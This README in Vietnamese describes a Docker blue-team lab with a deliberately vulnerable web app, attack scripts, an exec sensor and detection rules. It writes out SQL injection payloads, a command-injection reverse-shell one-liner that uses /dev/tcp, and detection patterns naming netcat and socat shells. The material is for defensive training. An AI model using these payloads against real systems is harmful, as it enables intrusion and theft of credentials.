# ADCTF Blue-Team Lab

Lab Docker dùng để **thực hành phát hiện tấn công (blue team)** trên một dịch vụ web cố tình có lỗ hổng, với đầy đủ luồng:

- **Thu thập log**: nginx access log (JSON), application log (JSON), exec log kiểu auditd (`EXECVE`), log phiên reverse shell.
- **Tấn công mô phỏng**: SQL injection, brute force / password spraying, command injection → reverse shell.
- **Phát hiện**: `defender` tail log, chạy rule và xuất alert ra `logs/alerts/alerts.jsonl` + `alerts.log`.

> ⚠️ **Chỉ dùng trong môi trường lab.** Các dịch vụ được thiết kế để bị khai thác. Web chỉ bind `127.0.0.1:8080` trên host, mạng Docker nội bộ `172.28.0.0/24`. Không expose ra ngoài.

---

## 1. Kiến trúc

```
 host (Kali)  ──►  http://127.0.0.1:8080
                         │
        docker network "adlab" (172.28.0.0/24)
 ┌───────────────────────┼──────────────────────────────────────────────┐
 │  adlab-victim          ▼                    172.28.0.10              │
 │    nginx :80  ──►  python app :5000 (chạy bằng user uid=1000 "app")  │
 │    /search  (SQLi)  /login (brute force)  /ping (command injection)  │
 │    log: /logs/nginx/access.log, /logs/app/app.log                    │
 │                                                                      │
 │  adlab-attacker   172.28.0.20    curl, python3, bash, nc             │
 │  adlab-sensor     172.28.0.40    privileged + pid=host, đọc tracefs  │
 │    log: /logs/audit/audit.log   (các bản ghi EXECVE kiểu auditd)     │
 │  adlab-defender   172.28.0.30    tail log + rule phát hiện            │
 │    log: /logs/alerts/alerts.jsonl, /logs/alerts/alerts.log           │
 └──────────────────────────────────────────────────────────────────────┘
```

Tất cả container đều mount thư mục host `./logs` vào `/logs` để bạn xem trực tiếp trên host.

| Container | IP | Vai trò |
|---|---|---|
| `adlab-victim` | `172.28.0.10` | nginx + web app Python (cố tình có SQLi, brute-forceable login, command injection) |
| `adlab-attacker` | `172.28.0.20` | máy tấn công (chứa script trong `/attacks`, listener reverse shell ở port 4444) |
| `adlab-sensor` | `172.28.0.40` | giám sát `execve` bằng ftrace, ghi log kiểu auditd |
| `adlab-defender` | `172.28.0.30` | phát hiện tấn công từ log, xuất alert |

---

## 2. Chạy nhanh

```bash
cd blue-team-lab

./lab.sh up            # build image + khởi động lab (xóa log cũ)
./lab.sh status        # trạng thái container, network, kích thước log, alert
./lab.sh demo          # chạy lần lượt 3 kịch bản tấn công và in alert
./lab.sh alerts        # in lại danh sách alert
./lab.sh down          # dừng và xóa container + network (giữ log)
```

Các lệnh khác:

```bash
./lab.sh attack sqli       # chỉ chạy SQLi
./lab.sh attack brute      # chỉ chạy brute force
./lab.sh attack revshell   # chỉ chạy command injection -> reverse shell
./lab.sh attack all        # chạy cả 3
./lab.sh logs defender -f  # xem log container defender (realtime)
./lab.sh shell attacker    # vào shell container attacker
./lab.sh shell victim      # vào shell container victim
./lab.sh reset             # down + up lại với log sạch
```

- Web UI: <http://127.0.0.1:8080> (thử nhanh: `/search?q=alice`, `/ping?host=127.0.0.1`).
- Sửa rule trong `defender/detector.py` xong thì chạy `./lab.sh reset` để build lại image và chạy với log sạch.
- Muốn giữ log cũ khi `up`: `KEEP_LOGS=1 ./lab.sh up`.

---

## 3. Log được thu thập ở đâu?

| File trên host | Nội dung |
|---|---|
| `logs/nginx/access.log` | JSON mỗi request: `time`, `remote_addr`, `method`, `uri` (nguyên bản, còn URL-encode), `status`, `bytes`, `user_agent`, `request_time`, `upstream_status` |
| `logs/nginx/error.log` | lỗi nginx |
| `logs/app/app.log` | JSON event của app: `search`, `sqli_error`, `login_ok`, `login_failed` (chỉ username, **không log password**), `cmd_exec`, `cmd_result`, `cmd_timeout`, `app_start`; mỗi dòng có `ts` và `src_ip` (lấy từ `X-Forwarded-For` do nginx set) |
| `logs/audit/audit.log` | Mỗi dòng là 1 tiến trình được exec trong container victim: `type=EXECVE msg=audit(<ts>:<seq>): pid=... ppid=... uid=... gid=... comm="..." exe="..." cmdline="..." filename="..." container="adlab-victim"` |
| `logs/alerts/alerts.jsonl` | Alert dạng JSON (machine-readable): `ts`, `rule`, `severity`, `source`, `src_ip`, `summary`, `evidence` |
| `logs/alerts/alerts.log` | Alert dạng text dễ đọc |
| `logs/attack/revshell_session.log` | Output phiên reverse shell mà attacker nhận được |

Ví dụ một dòng audit:

```
type=EXECVE msg=audit(2026-12-25T02:32:04.968Z:5): pid=34976 ppid=33848 uid=1000 gid=1000 comm="bash" exe="/bin/bash" cmdline="bash -c bash -i >& /dev/tcp/172.28.0.20/4444 0>&1" filename="/bin/bash" container="adlab-victim" res=success
```

---

## 4. Ba kịch bản tấn công & cách phát hiện

### 4.1. SQL Injection (`attacks/sqli.sh`)

- **Tấn công**: GET `/search?q=...` — app nối chuỗi SQL trực tiếp:
  `SELECT id, username, role FROM users WHERE username LIKE '%<q>%'`
  - Payload 1: `'` → lỗi SQLite (error-based, trả về `500` kèm thông báo lỗi).
  - Payload 2: `' OR '1'='1` → trả về toàn bộ user.
  - Payload 3: `x' UNION SELECT id, username || ':' || password, role FROM users-- -` → dump username/password (ví dụ `admin:admin123`).
- **Log nguồn**: `nginx/access.log` (URI chứa payload), `app/app.log` (event `sqli_error`).
- **Rule trong `defender/detector.py`**:
  - `SQLI_ATTEMPT` (high, source `nginx`): URL-decode 2 lần rồi so khớp các mẫu `union select`, tautology `' OR '1'='1`, SQL comment, `sleep(`, `information_schema`, stacked query, `load_file`/`into outfile`, `select ... from`, dấu quote trong `/search`.
  - `SQLI_ERROR` (high, source `app`): app báo lỗi SQLite khi xử lý input `/search`.
- **MITRE ATT&CK**: T1190 – Exploit Public-Facing Application.

### 4.2. Brute Force (`attacks/bruteforce.sh`)

- **Tấn công**: POST `/login` với username/password đoán (4 user × 12 mật khẩu phổ biến, `sleep 0.05`). Tài khoản `admin/admin123` xuất hiện trong wordlist nên cuối cùng đăng nhập thành công.
- **Log nguồn**: `app/app.log` (`login_failed`, `login_ok` kèm `username`, `src_ip`).
- **Rule trong `defender/detector.py`**:
  - `BRUTE_FORCE` (high): cùng một IP có ≥ 5 lần `login_failed` trong cửa sổ 30 giây (cảnh báo ở mốc 5, 10, 15, ...).
  - `BRUTE_FORCE_SUCCESS` (critical): có `login_ok` sau ≥ 3 lần thất bại trong 60 giây từ cùng IP → dấu hiệu tài khoản bị chiếm.
- **MITRE ATT&CK**: T1110 – Brute Force.
- Tinh chỉnh trong `defender/detector.py`: `BRUTE_WINDOW`, `BRUTE_THRESHOLD`, `BRUTE_SUCCESS_WINDOW`, `BRUTE_SUCCESS_MIN_FAILS`.

### 4.3. Command Injection → Reverse Shell (`attacks/reverse_shell.sh`)

- **Tấn công**: GET `/ping?host=...` — app chạy `subprocess.run("ping ... " + host, shell=True)`.
  Payload: `127.0.0.1; bash -c 'bash -i >& /dev/tcp/172.28.0.20/4444 0>&1' &`
  → victim (user `app`, uid 1000) kết nối ngược về attacker `172.28.0.20:4444`. Listener của attacker gửi `id; whoami; hostname; ls -la /app; exit` và ghi output vào `logs/attack/revshell_session.log` (chạy thật: `uid=1000(app) ...`).
- **Log nguồn**: `nginx/access.log` (host param chứa ký tự shell), `app/app.log` (`cmd_exec`), `audit/audit.log` (chuỗi exec: `/bin/sh -c ping ...; bash -c ...`, `bash -c bash -i >& /dev/tcp/...`, `bash -i`, ...).
- **Rule trong `defender/detector.py`**:
  - `COMMAND_INJECTION` (high, source `nginx`): tham số `host` của `/ping` có ký tự ngoài `[A-Za-z0-9_.:-]`.
  - `REVERSE_SHELL` (critical, source `audit-sensor`): cmdline/exe chứa `/dev/tcp/`, `/dev/udp/`, `bash -i`/`sh -i`, `nc -e`, `socat ... exec:`, `mkfifo ... nc`, `python -c ... socket ... connect`, `perl ... socket` (nhiều alert cho các bước trong chuỗi exec).
  - `COMMAND_INJECTION` (high, source `audit-sensor`): shell do uid 1000 chạy có ký tự `;`, `&&`, `|`, `$(`, backtick... (lệnh `ping` bình thường được whitelist bằng regex).
  - `SUSPICIOUS_EXEC` (medium, source `audit-sensor`): uid 1000 exec shell/netcat/curl/wget/python/perl bất thường ngoài lệnh `ping` hợp lệ.
- **MITRE ATT&CK**: T1190 (Command Injection), T1059.004 (Unix Shell), T1071 (Application Layer Protocol – reverse shell).

### Demo kết quả mong đợi (`./lab.sh demo`)

```
total alerts: 18
    9  HIGH      BRUTE_FORCE
    3  CRITICAL  REVERSE_SHELL
    3  HIGH      SQLI_ATTEMPT
    1  CRITICAL  BRUTE_FORCE_SUCCESS
    1  HIGH      COMMAND_INJECTION
    1  HIGH      SQLI_ERROR
```

---

## 5. Vì sao dùng sensor ftrace thay vì auditd?

- Kernel của VM này boot với **audit bị tắt** (`dmesg`: `audit: initializing netlink subsys (disabled)`, `audit_enabled=0`). Trong container privileged, `auditctl -s` / thêm rule trả về `Operation not permitted`, nên **không thể chạy auditd thật** trong môi trường này.
- Giải pháp của lab: container `adlab-sensor` (chạy `--privileged --pid=host`, mount `/sys/kernel/tracing`) tạo tracefs instance `adlab`, bật tracepoint `sched:sched_process_exec`, đọc `trace_pipe`, lọc sự kiện theo cgroup của container victim (`TARGET_CID` do `lab.sh` truyền vào), đọc `/proc/<pid>/{status,cmdline,cgroup,exe}` rồi ghi ra `logs/audit/audit.log` theo định dạng **auditd-style** (`type=EXECVE ...`).
- **Để dùng auditd thật trên host có audit bật**: xem `sensor/audit.rules` (rule tương đương: `-a always,exit -F arch=b64 -S execve -F key=exec`, watch `/etc/passwd`, `/etc/shadow`...). Khi đó có thể thay sensor bằng auditd ghi vào cùng file, nhưng cần sửa parser `AUDIT_RE` trong `defender/detector.py` cho định dạng auditd chuẩn (auditd ghi nhiều record `SYSCALL`/`EXECVE`/`PROCTITLE`, thường hex-encode argv).
- **Giới hạn của sensor**: với tiến trình sống rất ngắn (ví dụ `id`, `whoami`, `cat`), cmdline có thể không đọc kịp và để trống; khi đó log vẫn có `comm`, `exe`, `filename` (ví dụ `comm="id" exe="/usr/bin/id" filename="/usr/bin/id"`).

---

## 6. Gợi ý bài tập mở rộng

1. **Viết rule mới** trong `defender/detector.py` (rồi `./lab.sh reset`):
   - Phát hiện quét thư mục/web enumeration dựa trên nhiều response `404` từ cùng IP (gợi ý: dùng `gobuster` hoặc curl vòng lặp trong attacker).
   - Phát hiện SQLi dạng time-based / blind qua khoảng `request_time` bất thường.
   - Correlation: alert SQLi ngay sau đó có `login_ok` từ cùng IP, hoặc reverse shell sau command injection.
2. **Thử evade detector**: double URL-encode payload, đổi User-Agent, đổi IP nguồn (tạo thêm container attacker thứ 2 trong network `adlab`), payload `bash` không dùng `/dev/tcp` (ví dụ `mkfifo` + `nc`), rồi xem rule nào bắt được / trượt.
3. **Phòng thủ (defense)**: sửa app để parameterized SQL, bỏ `shell=True` (dùng `subprocess.run(["ping", ...])`), thêm rate-limit cho `/login` ở nginx, thêm rule chặn ký tự nguy hiểm — và quan sát alert thay đổi.
4. **Làm quen forensics**: dùng `logs/audit/audit.log` để dựng lại cây tiến trình (`pid`/`ppid`) của phiên reverse shell, đối chiếu với `logs/attack/revshell_session.log`.
5. **Đưa lên SIEM**: đẩy `logs/alerts/alerts.jsonl` và access log vào Elastic/Wazuh/Grafana Loki nếu muốn thực hành dashboard.

---

## 7. Troubleshooting

```bash
./lab.sh status                 # xem container có sống không
./lab.sh logs victim            # log khởi động nginx/app
./lab.sh logs sensor            # sensor có bắt được exec event không
./lab.sh logs defender          # detector có chạy không
ls -l logs/*/                   # log trên host
ss -ltnp | grep 8080            # kiểm tra port 8080
```

- **Sensor không ghi log**: kiểm tra host đã mount tracefs chưa (`mount | grep tracefs`); thử `ls /sys/kernel/tracing/instances`; xem `./lab.sh logs sensor`.
- **Không có alert**: chạy `./lab.sh status` xem defender còn sống không; đảm bảo attack chạy từ container attacker (`172.28.0.20`) chứ không phải từ host (`172.28.0.1` cũng được detect nhưng IP khác).
- **Port 8080 đang bận**: sửa `-p 127.0.0.1:8080:80` trong `lab.sh` hoặc tắt tiến trình đang chiếm port.
- **Dọn sạch hoàn toàn**: `./lab.sh down`; nếu muốn xóa image: `docker rmi adlab/victim adlab/sensor adlab/attacker adlab/defender`; xóa log: `rm -rf logs/*` (thư mục log do user `seno` sở hữu, file bên trong có thể do root tạo nhưng thư mục world-writable nên xóa được). Nếu còn tracefs instance: `ls /sys/kernel/tracing/instances` (sensor cố gắng tự `rmdir`, nếu còn sót có thể bỏ qua hoặc `sudo rmdir /sys/kernel/tracing/instances/adlab`).

---

## 8. Cấu trúc thư mục

```
ADCTF/
├── lab.sh                  # điều khiển lab (up/down/status/demo/attack/alerts/logs/shell)
├── README.md
├── victim/                 # nginx.conf, app.py (lỗ hổng), Dockerfile, entrypoint.sh
├── sensor/                 # sensor.py (ftrace exec sensor), audit.rules (tham khảo auditd), Dockerfile
├── attacker/               # Dockerfile, revshell_listener.py
├── defender/               # detector.py (rule phát hiện), Dockerfile
├── attacks/                # sqli.sh, bruteforce.sh, reverse_shell.sh, run_all.sh
└── logs/                   # nginx/, app/, audit/, alerts/, attack/ (mount vào /logs)
```
